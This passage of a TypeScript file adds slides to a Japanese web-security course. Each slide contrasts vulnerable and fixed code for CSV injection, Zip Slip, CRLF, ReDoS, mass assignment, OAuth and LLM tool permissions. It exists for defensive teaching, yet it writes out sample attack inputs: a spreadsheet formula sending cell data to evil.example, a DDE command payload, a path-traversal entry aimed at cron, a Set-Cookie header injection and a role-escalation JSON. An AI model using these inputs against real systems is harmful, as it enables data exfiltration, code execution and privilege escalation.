/**
 * 完全版スライドへの追補。PR Audit の全問が「教材の内容だけで」解けるよう、
 * 不足していた攻撃手法・防御策を該当モジュールへ差し込む（削る / 足す のみ。他は studySlidesFull の組み立てを維持）。
 * 1 スライドの箇条書きは 3〜4 行以内。詳細は note・コード比較へ。
 */
import { cmp, concept, flow, P } from "./studySlidesFull";
import type { StudySlide } from "./studyData";

interface Edit {
  /** タイトルに含まれる文字列で指定して、削除するスライド */
  drop?: string[];
  /** タイトルに含まれる文字列の直後へ挿入する（章見出しは直前のスライドを引き継ぐ） */
  add?: { after: string; slides: StudySlide[] }[];
}

const EXTRA: Record<string, Edit> = {
  /* ---------- s09 XSS・クライアント出力 ---------- */
  s09: {
    drop: ["攻撃 3：被害の広がり方"],
    add: [
      {
        after: "少し高度な NG 例：リンクと innerHTML",
        slides: [
          cmp(
            "出口はブラウザだけではない：CSV インジェクション",
            ["NG: 利用者の入力をそのまま CSV へ", 'const row = [u.displayName, u.memo].join(",");\n// memo = =HYPERLINK("https://evil.example/?"&A1,"詳細")', 1],
            [
              "OK: 先頭の記号を無効化して引用",
              'const safe = (v: string) => (/^[=+\\-@\\t\\r]/.test(v) ? "\'" + v : v).replace(/"/g, \'""\');\nconst row = [u.displayName, u.memo].map((v) => `"${safe(v)}"`).join(",");',
              1,
            ],
            "= + - @ で始まるセルは、表計算ソフトが「数式」として実行する。先頭に ' を付けて、ただの文字にする。",
            "【日本語訳】/^[=+\\-@\\t\\r]/ は「= + - @ タブ 改行 のどれかで始まる」という意味です。該当したら先頭に ' を足し、表計算ソフトが数式として解釈しないようにします。引用符で囲むだけでは数式は防げません（CWE-1236）。【バイパス例】先頭が = + - @ のほか、タブ・復帰でも数式として扱われる表計算があります。古い DDE 形式（+cmd|' /C calc'!A0）も同じ入口です。引用符で囲むだけでは防げないため、先頭に ' を付けてただの文字にします。",
          ),
          cmp(
            "出口はブラウザだけではない：postMessage の送信元",
            [
              "NG: 送信元の確認が部分一致",
              'window.addEventListener("message", (e) => {\n  if (e.origin.includes("secverify")) applyTheme(e.data);\n});\n// https://secverify.evil.example も通る',
              2,
            ],
            [
              "OK: origin を完全一致 + 中身を検証",
              'const ALLOWED = new Set(["https://app.secverify.example"]);\nwindow.addEventListener("message", (e) => {\n  if (!ALLOWED.has(e.origin)) return;\n  const msg = ThemeMessage.safeParse(e.data);\n  if (msg.success) applyTheme(msg.data);\n});',
              3,
            ],
            "event.origin は「完全一致の許可リスト」で確認し、届いた中身も型で検証する。",
            "【日本語訳】includes は部分一致のため、似た名前の別ドメインが通ります。Set.has で完全一致にし、さらに Zod などで形を確かめてから使います（CWE-346）。【バイパス例】includes(\"secverify\") は、https://secverify.evil.example や https://evil-secverify.example でも通ります。許可する origin を Set に入れて、完全一致で比べます。送信側も targetOrigin に \"*\" を使いません。",
          ),
        ],
      },
    ],
  },

  /* ---------- s10 CSRF ---------- */
  s10: {
    add: [
      {
        after: "実務の安全例：JSON のみ受け付ける",
        slides: [
          flow(
            "WebSocket の盲点：Origin を見ないと乗っ取られる（CSWSH）",
            "WebSocket の接続は CORS のプリフライトで守られない。サーバーが Origin を確認しないと、他サイトから「ログイン済みの本人」として接続できる。",
            [
              ["adm", "ログイン中の利用者", "client"],
              ["evil", "攻撃者のページ", "attacker"],
              ["ws", "WebSocket サーバー", "server"],
              ["chk", "Origin 許可リスト", "defense"],
            ],
            [
              ["adm", "evil", "攻撃者のページを開く"],
              ["evil", "ws", "new WebSocket(\"wss://app/ws\")", true],
              ["adm", "ws", "Cookie が自動で付いて接続される", true],
              ["ws", "evil", "Origin を見ずに承認 → 本人として操作できる", true],
              ["ws", "chk", "対策: Upgrade 時に Origin を確認し、不一致なら 403"],
            ],
            "WebSocket のハンドシェイクは単純な GET で、ブラウザは CORS のプリフライトを行いません。Cookie 認証の WebSocket は、Upgrade の時点で Origin を許可リストと照合し、できれば短命トークンも併用します（CWE-1385）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s12 セッション・署名 ---------- */
  s12: {
    add: [
      {
        after: "コード比較：ログアウトとパスワード変更",
        slides: [
          cmp(
            "コード比較：Webhook の署名検証とリプレイ防止",
            [
              "NG: 本文だけの署名 + 通常の比較",
              'const sig = req.headers.get("x-signature");\nif (sig === hmacSha256(secret, rawBody)) {\n  await handlePayment(JSON.parse(rawBody));\n}',
              2,
            ],
            [
              "OK: 時刻込み・定数時間比較・重複排除",
              "const { t, v1 } = parseHeader(req); // t=送信時刻\nif (Math.abs(Date.now() / 1000 - t) > 300) return reject();\nconst expected = hmacSha256(secret, `${t}.${rawBody}`);\nif (!timingSafeEqual(v1, expected)) return reject();\nif (!(await markProcessed(event.id))) return ok(); // 再送は無視",
              2,
            ],
            "署名は「誰が送ったか」、時刻は「いつ送ったか」、イベント ID は「1 回だけ」を守る。3 つ揃えて初めて再送を防げる。",
            "【日本語訳】timingSafeEqual は「比較にかかる時間が、どこで食い違ったかによらず一定」の比較です。通常の === は食い違った位置で止まるため、時間差から署名を推測される恐れがあります。時刻を署名の対象に含めると、盗まれたリクエストを後から再送しても許容時間（例: 5 分）を過ぎて拒否できます（CWE-345 / CWE-294）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s13 認証・暗号 ---------- */
  s13: {
    drop: ["攻撃 2：トークンを平文で保存してしまう"],
    add: [
      {
        after: "コード比較：トークンの作り方",
        slides: [
          cmp(
            "コード比較：アカウント列挙を防ぐ",
            [
              "NG: 存在の有無で応答が変わる",
              'const user = await db.user.findUnique({ where: { email } });\nif (!user) return json({ error: "登録されていません" }, 404);\nawait sendResetMail(user.email);\nreturn json({ message: "送信しました" }, 200);',
              2,
            ],
            [
              "OK: 常に同じ応答・同じ処理時間",
              'const user = await db.user.findUnique({ where: { email } });\nif (user) void queueResetMail(user.email); // 待たずに非同期\nreturn json({ message: "登録があればメールを送りました" }, 202);',
              3,
            ],
            "ステータス・文面・処理時間の 3 つを揃える。メール送信を待つかどうかでも、時間差から存在が分かる。",
            "【日本語訳】404 と 200 の違い、文面の違い、メール送信を待つ分の処理時間の違いは、どれも「そのメールアドレスは登録されている」というヒントになります。攻撃者は大量に試して、有効なアドレスの一覧を作れます（CWE-204）。【バイパス例】ステータスと文面を揃えても、応答時間（メール送信を待つか）、Set-Cookie の有無、リダイレクト先の違いから判別されます。登録画面の「このメールは使用済み」や、ログインのエラー文言の違いも同じです。レート制限も併用します。",
          ),
          cmp(
            "コード比較：固定 IV から、ランダム Nonce + AEAD へ",
            [
              "NG: 全て 0 の IV を使い回す",
              'const IV = Buffer.alloc(16, 0);\nconst c = createCipheriv("aes-256-cbc", KEY, IV);\nreturn Buffer.concat([c.update(plain, "utf8"), c.final()]);',
              1,
            ],
            [
              "OK: 毎回ランダムな Nonce + 改ざん検知付き",
              'const nonce = randomBytes(12);\nconst c = createCipheriv("aes-256-gcm", KEY, nonce);\nconst enc = Buffer.concat([c.update(plain, "utf8"), c.final()]);\nreturn Buffer.concat([nonce, c.getAuthTag(), enc]); // 復号時に先頭から取り出す',
              1,
            ],
            "同じ鍵で IV / Nonce を使い回さない。保存時に暗号文へ添えれば、復号で困らない。GCM なら改ざんも検知できる。",
            "【日本語訳】固定の IV だと、同じ平文は常に同じ暗号文になり、DB を見た人が「同じ値のレコード」を見分けられます。GCM は暗号化と改ざん検知を同時に行う方式（AEAD）で、Nonce は鍵ごとに一意であれば、秘密にする必要はありません（CWE-329）。【バイパス例】CBC は改ざんを検知できません。前の暗号文ブロック（先頭ブロックなら IV）の 1 ビットを反転すると、次の平文ブロックの同じビットが反転します（ビットフリッピング）。固定 IV なら、同じ平文の先頭ブロックが一致して、同じ値のレコードも見分けられます。GCM は、改ざんされると復号に失敗します。",
          ),
        ],
      },
    ],
  },

  /* ---------- s15 認可・DB ---------- */
  s15: {
    drop: ["なぜ「アプリ側のチェック」では足りないか", "コード比較：ビューと関数の権限"],
    add: [
      {
        after: "コード比較：update のポリシー",
        slides: [
          cmp(
            "コード比較：Mass Assignment（まとめて代入）",
            [
              "NG: リクエストの本文をそのまま更新へ",
              "const body = await req.json();\nawait db.user.update({ where: { id: session.userId }, data: { ...body } });\n// body に role: \"ADMIN\" を足すだけで昇格",
              2,
            ],
            [
              "OK: 更新してよい項目だけを取り出す",
              "const Patch = z.object({ displayName: z.string().max(50), bio: z.string().max(300) }).strict();\nconst data = Patch.parse(await req.json());\nawait db.user.update({ where: { id: session.userId }, data });",
              1,
            ],
            "「受け取った物を全部入れる」をやめ、許可した項目だけを明示的に取り出す。",
            "【日本語訳】...body はオブジェクトの中身を展開して全部渡す書き方です。strict() は「決めた項目以外が混ざっていたら失敗」にします。role や isAdmin のような権限の項目は、更新の入口に置かないのが原則です（CWE-915）。【バイパス例】画面に無い項目でも JSON に足せます: {\"displayName\":\"a\",\"role\":\"ADMIN\",\"isStaff\":true,\"creditCents\":999999}。ネストした {\"profile\":{\"role\":\"ADMIN\"}} や、後から DB に追加された列も同じように通ります。除外リストではなく、許可リスト（strict なスキーマ）で守ります。",
          ),
          cmp(
            "コード比較：GraphQL はフィールド単位で認可する",
            [
              "NG: 入口の user だけ守る",
              "User: {\n  apiKeys: (parent, _, ctx) =>\n    ctx.db.apiKey.findMany({ where: { userId: parent.id } }),\n},\n// user(id) は他人でも引ける → ネストの apiKeys も丸見え",
              2,
            ],
            [
              "OK: リゾルバごとに「本人か」を確認",
              "User: {\n  apiKeys: (parent, _, ctx) => {\n    if (ctx.user?.id !== parent.id) throw new ForbiddenError();\n    return ctx.db.apiKey.findMany({ where: { userId: parent.id } });\n  },\n},",
              2,
            ],
            "GraphQL は同じデータに複数の経路から届く。守るのは入口ではなく、データを返すリゾルバごと。",
            "【日本語訳】parent は「ひとつ上の階層で返したユーザー」です。入口で守っていても、別の経路でそのユーザーのフィールドが辿られます。各リゾルバで本人確認をするのが BOLA（オブジェクト単位の認可漏れ）の対策です（CWE-639）。",
          ),
          cmp(
            "コード比較：Middleware だけに頼らない（多層防御）",
            [
              "NG: 「middleware で守っているから不要」",
              "// middleware.ts で /api/internal/* を保護済み\nexport async function GET(req: NextRequest) {\n  return NextResponse.json(await db.user.findMany());\n}",
              1,
            ],
            [
              "OK: データ層でも毎回、認可を確認",
              "export async function GET(req: NextRequest) {\n  const session = await requireSession(req);\n  assertRole(session, \"ADMIN\");\n  return NextResponse.json(await dal.listUsers(session.orgId));\n}",
              2,
            ],
            "middleware は入口の 1 枚目。ルートとデータアクセス層でも、同じ確認を行う。",
            "【日本語訳】middleware は URL の一致に頼るため、バイパスのヘッダ（CVE-2025-29927 型）、内部呼び出し、設定ミス、将来の matcher 変更で効かなくなることがあります。DAL（データアクセス層）に認可を置けば、入口が破られても被害が広がりません（CWE-862）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s17 インジェクション・ファイル処理 ---------- */
  s17: {
    drop: ["パスの安全な扱い方", "攻撃の流れ：ダウンロード機能の replace", "攻撃 3：圧縮ファイルの展開で、棚の外に書く"],
    add: [
      {
        after: "コード比較：外部コマンドの起動",
        slides: [
          cmp(
            "コード比較：ファイルアップロードの検証",
            [
              "NG: 拡張子と元の名前を信用",
              'if (!file.name.match(/\\.(png|jpg|svg)$/i)) return bad();\nawait writeFile(path.join(PUBLIC_DIR, file.name), buf);\n// svg に <script> / 名前に ../',
              2,
            ],
            [
              "OK: 中身で判定・UUID で保存・別オリジンで配信",
              'const type = await fileTypeFromBuffer(buf); // マジックバイト\nif (!["image/png", "image/jpeg"].includes(type?.mime ?? "")) return bad();\nconst name = crypto.randomUUID() + "." + type.ext;\nawait putObject(PRIVATE_BUCKET, name, buf); // 配信は assets.example（別オリジン）',
              1,
            ],
            "名前・拡張子・Content-Type は全て利用者の自己申告。中身で確かめ、名前はサーバーが決める。",
            "【日本語訳】マジックバイトは、ファイルの先頭に書かれた「種類の目印」です。SVG は中にスクリプトを書けるため、画像として許可しないか無害化します。保存名を UUID にするとパス操作を防げ、別オリジンで配信すれば、万一スクリプトが入っても本体の Cookie に触れません（CWE-434）。",
          ),
          concept(
            "「中身が解釈される」入力：SSTI・NoSQL・XXE",
            [
              "テンプレート：利用者の文字列を、テンプレートとして実行しない",
              "NoSQL：{ $ne: null } のような「演算子」を、値として受け取らない",
              "XML：外部実体（<!ENTITY>）の展開を無効にする",
              "オブジェクト：__proto__ / constructor キーを、そのままマージしない（プロトタイプ汚染）",
            ],
            [
              P("SSTI", "ejs.render(userTemplate)", "テンプレートの式が、サーバー上で動く", "danger"),
              P("NoSQL", 'findOne({ email, token })  // token = {"$ne": null}', "型が文字列とは限らない → 常に一致", "danger"),
              P("XXE", "parseXml(xml, { noent: true })", "外部実体で、サーバー上のファイルや内部 URL を読まれる", "danger"),
              P("対策", "固定テンプレート + 値の埋め込み / typeof === \"string\" / noent: false, nonet: true", "入力は「値」にだけ使う", "safe"),
            ],
            "共通点は「入力が、データではなく命令として解釈される」こと。SSTI は固定のテンプレートへ値だけを渡し（CWE-1336）、NoSQL は Zod 等で文字列型に固定し（CWE-943）、XML は DTD・外部実体を無効にします（CWE-611）。JSON のマージで __proto__ を受け入れると、全オブジェクトの既定値が書き換わる（CWE-1321）ため、キーの許可リストか Object.create(null) を使います。",
          ),
          cmp(
            "コード比較：Zip Slip（展開先のすり抜け）",
            [
              "NG: エントリ名をそのまま結合",
              "for (const entry of zip.getEntries()) {\n  const dest = path.join(extractDir, entry.entryName);\n  await fs.writeFile(dest, entry.getData());\n}\n// entryName = ../../app/.env",
              2,
            ],
            [
              "OK: 解決後のパスを、展開先の内側に限定",
              "const root = path.resolve(extractDir);\nfor (const entry of zip.getEntries()) {\n  const dest = path.resolve(root, entry.entryName);\n  if (!dest.startsWith(root + path.sep)) throw new Error(\"ZIP_SLIP\");\n  await fs.writeFile(dest, entry.getData());\n}",
              4,
            ],
            "圧縮ファイルの中の名前も、利用者の入力。解決（resolve）した後の位置が、展開先の内側か確かめる。",
            "【日本語訳】../ を含む名前だと、展開先の外にファイルを書けます。path.resolve で「本当の場所」にしてから、展開先 + 区切り文字で始まるかを見ます。シンボリックリンクを含むアーカイブは、リンクの展開も拒否します（CWE-22 / CWE-59）。【バイパス例】entryName を ../../etc/cron.d/x にされると、展開先の外へ書き込まれます。「.. を空文字に置換」では、....// が置換後に ../ へ戻って回避されます。join した結果を resolve し、展開先ディレクトリの配下か（startsWith(dir + path.sep)）で判定し、シンボリックリンクのエントリも拒否します。",
          ),
          cmp(
            "コード比較：eval / new Function をやめて、AST の許可リストへ",
            [
              "NG: 利用者の式をそのまま実行",
              'const fn = new Function("score", `return ${body.formula}`);\nreturn fn(body.score);\n// formula = process.exit(1) / require("child_process")...',
              1,
            ],
            [
              "OK: 構文木を検査し、許可した形だけ評価",
              'const expr = parseExpressionAt(formula, 0, { ecmaVersion: 2022 });\nif (expr.end !== formula.length) throw new Error("TRAILING");\nvalidate(expr); // Literal / score / 四則演算 / Math.min 等だけ許可（computed アクセスは拒否）\nreturn evaluate(expr, score); // 自前の評価器で計算',
              2,
            ],
            "「式を文字列で受け取って実行する」設計自体を避ける。必要なら、許可リスト方式の評価器を自作する。",
            "【日本語訳】AST は、式を木構造に分解したものです。許可する種類（数値・score・四則演算・Math.min など）だけを通し、それ以外を拒否します。式の後ろに別の文が連結されていないか（expr.end）と、obj[\"constructor\"] のようなブラケット記法も拒否します（CWE-95 / CWE-94）。",
          ),
        ],
      },
    ],
  },

  /* ---------- s19 HTTP ヘッダ・キャッシュ ---------- */
  s19: {
    drop: ["守りの 3 点セット：CORS・CSRF・ヘッダ"],
    add: [
      {
        after: "コード比較：全ページにヘッダを付ける",
        slides: [
          cmp(
            "コード比較：認証済みレスポンスをキャッシュさせない",
            [
              "NG: 共有キャッシュで保存されうる",
              '// 利用者ごとの JSON なのに…\nreturn new Response(JSON.stringify(me), {\n  headers: { "Cache-Control": "public, max-age=300, s-maxage=300" },\n});',
              3,
            ],
            [
              "OK: private + no-store、Cookie で内容が変わると宣言",
              'return new Response(JSON.stringify(me), {\n  headers: {\n    "Cache-Control": "private, no-store",\n    Vary: "Cookie",\n  },\n});',
              3,
            ],
            "利用者ごとに内容が違う応答は、共有キャッシュ（CDN・プロキシ）に保存させない。",
            "【日本語訳】public と s-maxage は、CDN などの共有キャッシュにも保存を許します。すると、別の利用者へ他人の応答が返る事故が起きます。private は「ブラウザだけ」、no-store は「保存しない」、Vary は「この条件で内容が変わる」という意味です（CWE-524）。",
          ),
          cmp(
            "コード比較：CRLF インジェクション（ヘッダの改行）",
            [
              "NG: 入力をそのままヘッダ値へ",
              'res.setHeader("Content-Disposition", `attachment; filename="${filename}"`);\n// filename = a.csv"\\r\\nSet-Cookie: sid=攻撃者の値',
              1,
            ],
            [
              "OK: 改行を拒否し、安全な名前に限定",
              'if (/[\\r\\n]/.test(filename)) return bad();\nconst safe = filename.replace(/[^\\w.\\-]/g, "_");\nres.setHeader("Content-Disposition", `attachment; filename="${safe}"`);',
              1,
            ],
            "ヘッダの値に利用者の入力を入れるなら、改行（CR / LF）を許さない。",
            "【日本語訳】\\r\\n はヘッダの区切りです。入力に含まれると、攻撃者が別のヘッダ（Set-Cookie など）や応答本文を差し込めます。今の Node.js は不正な値を拒否しますが、他の層（プロキシ・古いランタイム）でも通らないよう、入力側で止めます（CWE-113）。【バイパス例】%0d%0a（URL エンコードされた改行）に「Set-Cookie: sid=攻撃者の値」を続けて送ると、セッション固定やレスポンス分割に使われます。\\r と \\n を含む値は拒否し、ヘッダーに入れる値は許可リストから選びます。ランタイムが不正な値を弾く場合も、それに頼らない設計にします。",
          ),
        ],
      },
    ],
  },

  /* ---------- s20 レート制限・DoS ---------- */
  s20: {
    drop: ["「同時」って、どれくらい？", "攻撃 2：在庫・残高の同時の引き出し"],
    add: [
      {
        after: "コード比較：レート制限",
        slides: [
          cmp(
            "コード比較：ReDoS（正規表現で CPU を止められる）",
            [
              "NG: 入れ子の繰り返し",
              'const domainValid = /^([a-zA-Z0-9]+\\.?)+$/.test(domain);\n// "aaaaaaaaaaaaaaaaaaaaaaaa!" で数秒〜数分固まる',
              1,
            ],
            [
              "OK: 長さを先に制限し、曖昧さのない形に",
              'if (domain.length > 253) return bad();\nconst labelOk = domain.split(".").every((l) => /^[a-zA-Z0-9-]{1,63}$/.test(l));',
              2,
            ],
            "入力の長さを先に絞り、(a+)+ のような入れ子の繰り返しは書かない。",
            "【日本語訳】( ... + )+ のように繰り返しの中で繰り返すと、一致しないときに試す組み合わせが指数的に増えます（破滅的バックトラッキング）。Node.js は単一スレッドなので、1 件の入力で全員の処理が止まります（CWE-1333）。【バイパス例】/^([a-zA-Z0-9]+\\.?)+$/ に、aaaaaaaaaaaaaaaaaaaaaaaaaaaa! のように「最後で失敗する」長い文字列を送ると、分割の組み合わせが指数的に増えて CPU が止まります。入力の長さを先に制限し、入れ子の量指定子を避け、必要なら線形時間の正規表現エンジン（RE2 など）を使います。",
          ),
          cmp(
            "コード比較：GraphQL の深さ・件数・バッチを制限する",
            [
              "NG: 制限のないクエリ",
              "const server = new ApolloServer({ typeDefs, resolvers });\n// { user { friends { friends { friends { ... } } } } } や\n// 1 リクエストに 1000 個のクエリ（バッチ）",
              1,
            ],
            [
              "OK: 深さ・複雑さ・バッチ数に上限",
              "const server = new ApolloServer({\n  typeDefs,\n  resolvers,\n  allowBatchedHttpRequests: false,\n  validationRules: [depthLimit(6), costLimit({ maximumCost: 1000 })],\n});",
              4,
            ],
            "1 回のリクエストで使える作業量に、上限を決める。回数だけでなく「重さ」も数える。",
            "【日本語訳】GraphQL は 1 回のリクエストで、深い入れ子や大量のバッチを要求できます。HTTP のリクエスト回数で制限しても、1 回が極端に重いと止まりません。深さ・コスト・件数で制限し、バッチは無効または少数にします（CWE-400 / CWE-770）。",
          ),
          cmp(
            "コード比較：プロキシのヘッダを信じない（レート制限のキー）",
            [
              "NG: 偽装できるヘッダをキーに",
              'const key = req.headers.get("x-forwarded-for")?.split(",")[0] ?? "unknown";\nconst { success } = await ratelimit.limit(key);\n// 毎回違う値を送れば、制限に当たらない',
              1,
            ],
            [
              "OK: 認証済み ID をキーに（IP は信頼できる経路のみ）",
              "const session = await requireSession(req);\nconst { success } = await ratelimit.limit(`user:${session.userId}`);\n// IP を使うなら、信頼済みプロキシが上書きした値だけ",
              2,
            ],
            "クライアントが書き換えられる値は、制限の鍵にしない。鍵は「サーバーが知っている ID」を使う。",
            "【日本語訳】X-Forwarded-For は、信頼できるプロキシが上書きしない限り、クライアントが自由に書ける値です。ログイン前のエンドポイントでは、アカウント名・端末など複数の鍵を組み合わせ、信頼境界（どこまでが自分の管理下か）を決めて使います（CWE-307 / CWE-348）。",
          ),
        ],
      },
    ],
  },
};

/* ===================== Phase C: 実務深度アップグレード ===================== */
const EXTRA_C: Record<string, Edit> = {
  /* ---------- s14 OAuth / OIDC：3 つの責務境界 + BFF ---------- */
  s14: {
    drop: ["コード比較：ログイン後の処理"],
    add: [
      {
        after: "認可コードフロー（PKCE つき）",
        slides: [
          concept(
            "state・PKCE・nonce：似ているが、守る相手が違う",
            [
              "state：「自分が始めたログインか」を確かめる（CSRF 防止）",
              "PKCE：「コードを引き換えるのは、始めた本人か」を確かめる（コード横取り防止）",
              "nonce：「この ID トークンは、今回のログイン用か」を確かめる（リプレイ・すり替え防止）",
            ],
            [
              P("state", "開始時に作ってセッションへ保存 → 戻りで一致を確認", "守る相手: 外から差し込まれた認可コード（CSRF）", "safe"),
              P("PKCE", "code_verifier を保存 / code_challenge を送る → 引き換え時に verifier を送る", "守る相手: 認可コードを盗んだ第三者", "safe"),
              P("nonce", "開始時に作って保存 → ID トークン内の nonce と一致を確認", "守る相手: 別のログインで発行された ID トークンの流用", "safe"),
              P("どれか 1 つで足りる？", "足りない", "責務が別なので、public client では 3 つとも使う", "danger"),
            ],
            "state は「リクエストの紐付け」、PKCE は「引き換えの紐付け」、nonce は「ID トークンの紐付け」です。RFC 9700 は、認可コードフローでは PKCE を全クライアントで使うことを求めています（CWE-352 / CWE-287）。",
          ),
        ],
      },
      {
        after: "コード比較：ID トークンの扱い",
        slides: [
          flow(
            "SPA のトークン保管：BFF（Backend For Frontend）パターン",
            "ブラウザにトークンを持たせない。ログインとトークン管理をサーバー側（BFF）へ寄せ、ブラウザには HttpOnly の Cookie だけを渡す。",
            [
              ["spa", "SPA（ブラウザ）", "client"],
              ["bff", "BFF（自社サーバー）", "server"],
              ["idp", "IdP（認可サーバー）", "internal"],
              ["api", "リソース API", "internal"],
              ["xss", "XSS で動くスクリプト", "attacker"],
            ],
            [
              ["spa", "bff", "ログイン開始（state / PKCE は BFF が管理）"],
              ["bff", "idp", "認可コードを引き換え → アクセストークンを取得"],
              ["bff", "spa", "HttpOnly + Secure + SameSite の Cookie だけを返す"],
              ["spa", "bff", "API 呼び出し（Cookie 付き）"],
              ["bff", "api", "BFF がトークンを付けて中継"],
              ["xss", "spa", "XSS でも、トークンそのものは盗めない（操作の悪用は残る）", true],
            ],
            "トレードオフ: localStorage に置く実装は簡単ですが、XSS 1 つでトークンが盗まれ、盗んだ後も別の場所から使えます。BFF は構成が増える代わりに、トークンがブラウザに届きません。ただし XSS による「その場での操作」は防げないため、XSS 対策と CSRF 対策（SameSite・Origin 検証）は引き続き必要です。",
          ),
        ],
      },
    ],
  },

  /* ---------- s23 LLM：最小権限・承認ゲート・スキーマ検証 ---------- */
  s23: {
    drop: ["コード比較：メール送信ツール", "コード比較：SQL 検索ツール"],
    add: [
      {
        after: "守りの 3 本柱",
        slides: [
          cmp(
            "Tool Calling / MCP：エージェントに渡す権限は、最小に",
            [
              "NG: 何でもできるツールを、全部登録",
              "const tools = {\n  run_sql: (q: string) => db.$queryRawUnsafe(q),\n  send_email: (to, body) => mail.send(to, body),\n  delete_records: (ids) => db.record.deleteMany({ where: { id: { in: ids } } }),\n};",
              2,
            ],
            [
              "OK: 用途ごとに絞り、利用者の権限で実行",
              "const tools = {\n  search_docs: { risk: \"read\", run: (q, ctx) => dal.searchDocs(ctx.user, q) },\n  draft_email: { risk: \"write\", run: (a, ctx) => dal.saveDraft(ctx.user, a) },\n};\n// 削除・外部送信は、ツールとして渡さない",
              2,
            ],
            "エージェントは「信頼できない文章を読んで、自分で判断する人」。持たせる道具と、実行する権限（誰の権限か）を最小にする。",
            "【日本語訳】MCP などでツールを足すほど、プロンプトインジェクションの被害が大きくなります。ツールは用途を絞り、リスク区分（read / write / destructive）を付け、実行は「呼び出した利用者の権限」で行います。サービスアカウントの強い権限で動かすと、利用者以上のことが出来てしまいます（CWE-269 / OWASP LLM06 過剰な権限）。",
          ),
          cmp(
            "破壊的操作は、人の承認ゲートを通す（Human-in-the-Loop）",
            [
              "NG: モデルの判断で、そのまま実行",
              "for (const call of calls) {\n  const tool = tools[call.name];\n  results.push(await tool.execute(call.args, ctx));\n}",
              3,
            ],
            [
              "OK: リスク区分で分け、write 以上は承認待ちに",
              "for (const call of calls) {\n  const tool = tools[call.name];\n  if (tool.risk !== \"read\") {\n    await queueApproval({ user: ctx.user, call }); // 人が内容を見て承認\n    results.push({ name: call.name, status: \"PENDING_APPROVAL\" });\n    continue;\n  }\n  results.push(await tool.run(call.args, ctx));\n}",
              3,
            ],
            "承認画面には「実行される内容そのもの」（宛先・件数・差分）を出す。モデルの説明文ではなく。",
            "【日本語訳】承認がモデルの要約文だけだと、注入された指示で偽の説明を作られます。承認する人には、実際の引数（送信先・削除対象）を見せます。承認の疲れ（毎回押すだけ）を避けるため、読み取りは自動、書き込み・削除・外部送信だけを承認にします（CWE-285 / OWASP LLM06）。",
          ),
        ],
      },
      {
        after: "コード比較：出力の描画",
        slides: [
          cmp(
            "LLM の出力は「信頼できない入力」：スキーマで検証してから使う",
            [
              "NG: 出力をそのまま SQL / コマンドへ",
              "const { sql } = JSON.parse(await llm(prompt));\nconst rows = await db.$queryRawUnsafe(sql);\n// 出力に \"; DROP TABLE ...\" が混ざる",
              2,
            ],
            [
              "OK: スキーマ検証 + 許可した操作だけ",
              "const Q = z.object({ filter: z.enum([\"open\", \"closed\"]), limit: z.number().int().max(100) }).strict();\nconst q = Q.parse(JSON.parse(await llm(prompt)));\nconst rows = await db.ticket.findMany({ where: { status: q.filter, orgId: ctx.orgId }, take: q.limit });",
              1,
            ],
            "LLM に SQL やコマンドを「書かせて実行」しない。選択肢を決めたスキーマで受け、実行は自前のコードで行う。",
            "【日本語訳】LLM の出力は、利用者や外部の文章に影響されます。Zod や JSON Schema で形と値の範囲を縛り、検証に失敗したら捨てます。SQL・OS コマンド・HTML へ渡す前の最後の関門であり、この下流では、パラメータ化クエリ、execFile の引数配列、エスケープ出力を使います（CWE-89 / CWE-78 / CWE-79 / OWASP LLM05 出力の不適切な扱い）。",
          ),
        ],
      },
    ],
  },

  /* ---------- 設計トレードオフ・実インシデント構造・レビュー指摘の言語化 ---------- */
  s08: {
    add: [
      {
        after: "サーバー設定：http は転送だけにする",
        slides: [
          concept(
            "設計トレードオフ：TLS をどこで終わらせるか",
            [
              "CDN / LB で終端：運用は楽。ただし、その先の社内通信が平文になる",
              "アプリまで暗号化（再暗号化）：安全だが、証明書の管理と遅延が増える",
              "結論は「信頼できる範囲」で決める。同じ VPC でも、侵害時の横移動を想定する",
            ],
            [
              P("終端を LB にする", "LB → アプリは http", "メリット: 証明書が 1 か所 / 弱点: 内側の盗聴・なりすまし", "neutral"),
              P("全区間で TLS", "LB → アプリも https（mTLS も可）", "メリット: 内側でも守られる / 弱点: 運用コスト", "safe"),
              P("判断の軸", "扱うデータ・規制・侵害時の被害", "個人情報・認証情報を運ぶなら、内側も暗号化", "safe"),
            ],
            "「どれが正解か」ではなく「何を守るために、どの運用コストを払うか」を言葉にできることが、レビューで求められます。PR では、終端位置と、その先の経路の前提（ネットワーク分離・mTLS の有無）を書いてもらいましょう（CWE-319）。",
          ),
        ],
      },
    ],
  },
  s18: {
    add: [
      {
        after: "コード比較：スキームと宛先の確認",
        slides: [
          concept(
            "設計トレードオフ：外部取得を、どう安全にするか",
            [
              "許可リスト（宛先を限定）：最も確実。ただし、利用者が任意の URL を貼る機能とは両立しない",
              "宛先 IP の検証（pinning）：任意 URL を許す機能向け。実装を誤ると抜け道が残る",
              "取得専用サーバーを分離：内部へ届かない経路で実行。構成と運用が増える",
            ],
            [
              P("許可リスト", "api.partner.example だけ", "強い / 柔軟性が低い", "safe"),
              P("IP 検証 + 固定", "名前解決 → 内部宛を拒否 → その IP に接続", "柔軟 / DNS Rebinding・リダイレクトも確認が必要", "neutral"),
              P("取得を分離", "メタデータ・内部 API に届かないネットワーク", "被害を構造で限定 / 運用コスト", "safe"),
            ],
            "要件（任意 URL を許すか）で選びます。どの方式でも、リダイレクトの追従、IPv6・10 進表記、メタデータ宛（169.254.169.254）を確認する点は共通です（CWE-918）。",
          ),
        ],
      },
    ],
  },
  s21: {
    add: [
      {
        after: "コード比較：外部アクションの指定",
        slides: [
          concept(
            "実インシデントの構造分析：依存関係が入口になるとき",
            [
              "入口：メンテナのアカウント乗っ取り、似た名前のパッケージ、CI の書き換え",
              "拡大：インストール時のスクリプトが、ビルド環境のシークレットを外へ送る",
              "共通の弱点：「最新を自動で取り込む」「配布物の来歴を確認しない」",
            ],
            [
              P("1. 入口", "公開済みパッケージに悪意のあるバージョンが出る", "自分のコードは無傷でも、取り込んだ時点で影響", "danger"),
              P("2. 実行", "npm install のスクリプト / CI の外部アクション", "ビルドサーバーの権限で、トークンが読まれる", "danger"),
              P("3. 防ぐ層", "ロックファイル・固定 SHA・npm ci・最小権限の CI", "「どれか 1 つ」ではなく、重ねて守る", "safe"),
            ],
            "特定の事件の細部ではなく、構造（入口 → 実行 → 拡大）で捉えると、別の事例にも当てはまります。自分の CI で「どの段階を止められるか」を確かめましょう（CWE-1104 / SLSA）。",
          ),
